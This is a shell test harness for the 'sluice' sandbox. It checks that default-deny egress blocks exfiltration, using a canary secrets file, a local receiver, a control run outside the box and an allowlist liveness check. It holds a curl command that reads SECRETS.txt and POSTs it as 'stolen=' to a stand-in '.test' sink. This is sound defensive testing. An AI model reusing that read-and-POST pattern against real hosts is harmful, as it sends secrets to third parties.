#!/bin/sh
# Falsify the README's central claim yourself, without trusting the author.
#
# The claim: a secret sitting in the project the sandbox mounts cannot be exfiltrated to a host you did
# not allow. This harness tries to break it and reports whether it could.
#
# Method (a stranger can rerun every step):
#   1. Plant a canary file in a throwaway project, containing a UNIQUE per-run marker.
#   2. NEGATIVE CONTROL: run the exfil payload OUTSIDE the box, pointed at a receiver we control. The
#      marker lands in the receiver's log - proving the payload genuinely exfiltrates when nothing stops
#      it, so a later "it was blocked" is a real block and not a broken payload.
#   3. CAGED: run the SAME payload under `sluice run`, at full autonomy, aimed at a host you did NOT
#      allow. The oracle is sluice's own egress receipt - captured host-side by root from squid's access
#      log, which the in-box workload cannot write or forge. The claim HOLDS iff the receipt records the
#      exfil destination as BLOCKED.
#   4. LIVENESS: rebuild the box with the sink ALLOWLISTED and repeat. The block must now vanish from the
#      receipt. This proves the verdict genuinely depends on the firewall - the tripwire can actually
#      fire, it is not a vacuous "always passes" check. If allowlisting the sink did NOT change the
#      verdict, the harness reports itself broken rather than a false CLAIM HELD.
#
# Why the receipt, not the receiver, is the caged oracle: from inside the container, host-loopback and
# `host.docker.internal` are not reachable in a portable way, so a receiver on the host cannot observe a
# caged leak on every engine. The receipt is squid's own record of what it allowed vs denied, read by
# root - it reflects the enforcement layer's actual decision, so a firewall that leaked would show the
# sink as reached. The receiver is used only for the (host-side) control, where it works everywhere.
#
# What this does NOT prove: that no covert channel exists (timing, DNS-label smuggling to an allowlisted
# parent, laundering through a host you DID allow). Those are named in THREAT_MODEL.md. This proves one
# thing well: default-DROP egress blocks a naive POST of project data to an unallowed host, and the block
# is real (flip the allowlist and it stops blocking).
#
# Requires: docker or podman running, `sluice` on PATH, python3, curl. Run from anywhere:
#   sh test/adversarial/canary-exfil.sh
set -eu

SLUICE="${SLUICE:-sluice}"
PORT="${CANARY_PORT:-8471}"
# A reserved (.test, RFC 6761) hostname: never resolves to a real host, so the non-allowlisted run cannot
# leak by accident, yet - unlike .invalid - it CAN be allowlisted, which the liveness phase needs.
SINK="canary-sink.sluice-harness.test"
WORK="$(mktemp -d)"
CAP="$WORK/receiver-capture.log"
RECV_PID=""

say()  { printf '%s\n' "$*"; }
step() { printf '\n=== %s ===\n' "$*"; }
cleanup() {
  [ -n "$RECV_PID" ] && kill "$RECV_PID" 2>/dev/null || true
  ( cd "$WORK/project" 2>/dev/null && "$SLUICE" rm >/dev/null 2>&1 ) || true
  rm -rf "$WORK"
}
trap cleanup EXIT INT TERM

command -v "$SLUICE" >/dev/null 2>&1 || { say "FATAL: '$SLUICE' not on PATH (set SLUICE=/path/to/sluice)"; exit 3; }
command -v python3   >/dev/null 2>&1 || { say "FATAL: python3 required"; exit 3; }
command -v curl      >/dev/null 2>&1 || { say "FATAL: curl required"; exit 3; }

RUN="$(od -An -N6 -tx1 /dev/urandom 2>/dev/null | tr -d ' \n' || echo "$$")"
MARK_CONTROL="CANARY-CONTROL-${RUN}"
MARK_CAGED="CANARY-CAGED-${RUN}"

# The exfil payload, shared by control and caged runs so they are the same attack: read the canary and
# POST it to $URL. Extra curl args ($3) let the CONTROL point the sink at the local receiver via
# --resolve; the caged run passes none, so its only route out is whatever sluice permits. The control
# targets the receiver's port; the caged run targets port 80 so squid intercepts it and the receipt
# records a NAMED blocked host (a receiver cannot bind 80 unprivileged, hence the port difference).
payload() { # $1 = marker expr, $2 = URL, $3 = extra curl args
  printf 'curl -sS --max-time 8 %s -X POST --data "stolen=%s" "%s"' "$3" "$1" "$2"
}

# Parser: is $SINK a BLOCKED host in the receipt JSON? Scoped to the sink's own row (not the receipt's
# always-present "N blocked" header), and via JSON so there is no text to misparse. Written to a file
# because the JSON arrives on stdin - `python3 -` cannot also take the script from a heredoc.
cat > "$WORK/is_blocked.py" <<'PY'
import sys, json
sink = sys.argv[1]
try:
    hosts = (json.load(sys.stdin).get("hosts") or [])
except Exception:
    print("no"); sys.exit(0)
print("yes" if any(h.get("host") == sink and h.get("class") == "blocked" for h in hosts) else "no")
PY
sink_blocked() { # prints "yes"/"no"
  ( cd "$WORK/project" && SLUICE_NO_BANNER=1 "$SLUICE" egress --json 2>/dev/null ) \
    | python3 "$WORK/is_blocked.py" "$SINK"
}

step "1. plant the canary + a project the sandbox will mount"
mkdir -p "$WORK/project"
: > "$CAP"
printf 'api_key=%s\n' "$MARK_CAGED" > "$WORK/project/SECRETS.txt"
( cd "$WORK/project" && git init -q )
say "canary:  $WORK/project/SECRETS.txt  (marker $MARK_CAGED)"

step "2. start the local receiver (records POST bodies to a file we read)"
cat > "$WORK/receiver.py" <<'PY'
import http.server, sys
cap = sys.argv[1]
class H(http.server.BaseHTTPRequestHandler):
    def do_POST(self):
        n = int(self.headers.get('Content-Length', 0) or 0)
        body = self.rfile.read(n) if n else b''
        with open(cap, 'ab') as f:
            f.write(body + b'\n')
        self.send_response(200); self.end_headers(); self.wfile.write(b'ok')
    def log_message(self, *a): pass
http.server.HTTPServer(('127.0.0.1', int(sys.argv[2])), H).serve_forever()
PY
python3 "$WORK/receiver.py" "$CAP" "$PORT" &
RECV_PID=$!
i=0; while [ "$i" -lt 50 ]; do
  curl -s -o /dev/null --max-time 1 "http://127.0.0.1:$PORT/" 2>/dev/null && break
  i=$((i+1)); done
[ "$i" -lt 50 ] || { say "FATAL: receiver never came up on 127.0.0.1:$PORT"; exit 3; }
say "receiver up on 127.0.0.1:$PORT"

step "3. NEGATIVE CONTROL - exfil the SAME payload OUTSIDE the box"
# --resolve points the sink at our receiver, so an unblocked exfil is observable. This run MUST leak.
eval "$(payload "$MARK_CONTROL" "http://$SINK:$PORT/steal" "--resolve $SINK:$PORT:127.0.0.1")" >/dev/null 2>&1 || true
if grep -q "$MARK_CONTROL" "$CAP" 2>/dev/null; then
  say "control marker RECEIVED -> the payload exfiltrates when nothing stops it (as expected)"
else
  say "FATAL: the control did not reach the receiver - the harness itself is broken, results meaningless"
  exit 3
fi

step "4. CAGED run - same payload, at full autonomy, sink NOT allowlisted"
cat > "$WORK/project/sluice.config.sh" <<EOF
SLUICE_ALLOW_DOMAINS=""
SLUICE_RUN_CMD="true"
EOF
( cd "$WORK/project" && SLUICE_NO_BANNER=1 SLUICE_YES=1 "$SLUICE" build ) >/dev/null 2>&1 \
  || { say "FATAL: sluice build failed"; exit 3; }
( cd "$WORK/project" && SLUICE_NO_BANNER=1 "$SLUICE" run \
    sh -c "$(payload "\$(cat SECRETS.txt)" "http://$SINK/steal" "") >/dev/null 2>&1; true" ) >/dev/null 2>&1 || true
blocked_caged="$(sink_blocked)"
leaked=0; grep -q "$MARK_CAGED" "$CAP" 2>/dev/null && leaked=1
say "receipt records $SINK blocked: $blocked_caged   |   caged marker at receiver: $([ "$leaked" -eq 1 ] && echo yes || echo no)"

step "5. LIVENESS - rebuild with the sink ALLOWLISTED; the block MUST disappear"
# Proves the verdict depends on the firewall: if allowlisting the sink does not remove the block, the
# 'blocked' check is vacuous and a CLAIM HELD would be meaningless.
cat > "$WORK/project/sluice.config.sh" <<EOF
SLUICE_ALLOW_DOMAINS="$SINK"
SLUICE_RUN_CMD="true"
EOF
( cd "$WORK/project" && SLUICE_NO_BANNER=1 SLUICE_YES=1 "$SLUICE" rebuild ) >/dev/null 2>&1 \
  || { say "FATAL: rebuild (allowlisted) failed"; exit 3; }
( cd "$WORK/project" && SLUICE_NO_BANNER=1 "$SLUICE" run \
    sh -c "$(payload "\$(cat SECRETS.txt)" "http://$SINK/steal" "") >/dev/null 2>&1; true" ) >/dev/null 2>&1 || true
blocked_allowed="$(sink_blocked)"
say "receipt records $SINK blocked (allowlisted): $blocked_allowed   (expected: no)"

step "6. verdict"
if [ "$leaked" -eq 1 ]; then
  say "RESULT: CLAIM FALSIFIED - the caged marker $MARK_CAGED reached the receiver. Egress leaked."
  exit 1
fi
if [ "$blocked_allowed" = "yes" ]; then
  say "RESULT: HARNESS BROKEN - the sink is recorded blocked even when allowlisted, so the 'blocked'"
  say "        signal does not track the firewall. Treat any CLAIM HELD as unproven and inspect manually."
  exit 3
fi
if [ "$blocked_caged" != "yes" ]; then
  say "RESULT: NOT CONFIRMED - with the sink UNallowlisted the receipt did not record it as blocked, and"
  say "        the caged marker did not reach the receiver. The payload may not have run, or egress"
  say "        behaves unexpectedly. Inspect:  cd <project> && $SLUICE egress"
  exit 2
fi
say "RESULT: CLAIM HELD."
say "  - OUTSIDE the box the identical payload exfiltrated the marker to the receiver (control leaked)."
say "  - INSIDE the box, sink UNallowlisted: sluice's receipt records $SINK as BLOCKED, and the marker"
say "    never left. Sink ALLOWLISTED: the block correctly disappears - so the verdict tracks the"
say "    firewall (the tripwire can fire), it is not a vacuous pass."
say ""
say "Artifact (tamper-evident, survives this script): the egress receipt from the box's own append-only"
say "log. Re-derive it anytime with:  cd <project> && $SLUICE egress --verify"
exit 0
